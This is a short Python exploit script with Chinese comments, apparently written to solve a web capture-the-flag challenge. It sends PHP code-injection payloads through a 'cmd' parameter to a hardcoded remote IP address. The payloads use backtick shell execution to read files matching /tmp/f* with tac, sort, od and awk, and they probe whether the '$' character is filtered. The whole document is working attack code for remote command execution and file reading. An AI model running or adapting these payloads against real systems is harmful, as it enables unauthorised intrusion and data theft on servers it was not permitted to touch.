import urllib.request, urllib.parse
T="http://211.103.180.146:34520/"
def run(label, php):
    url=T+"?cmd="+urllib.parse.quote(php, safe="")
    b=urllib.request.urlopen(url, timeout=25).read()
    net=b[80:]
    print(f"[{label:32}] {url[len(T):]}\n{'':32} net={net[:100]!r}")

print("=== 你的原始 payload, 逐字符复现 ===")
run("echo `tac /tmp/f*`>",  "echo `tac /tmp/f*`>")
print("=== 同样结构换成存在的命令 ===")
run("echo `sort /tmp/f*`>",  "echo `sort /tmp/f*`>")
run("echo `od /tmp/f*`>",    "echo `od /tmp/f*`>")
run("echo `awk 1 /tmp/f*`>", "echo `awk 1 /tmp/f*`>")
print("=== $ 是不是被挡 (我之前的 for 循环炸了) ===")
run("a$b?>X", "print('a'.'$'.'b')?>X")
run("print('$')?>X", "print('$')?>X")
run("dollar test", "print(1+1)?>X")
print("=== tac 到底在不在 ===")
run("tac 版本", "print(`tac --version 2>&1`)?>X")
run("tac 高度", "print(strlen(`tac /tmp/f* 2>/dev/null`))?>X")
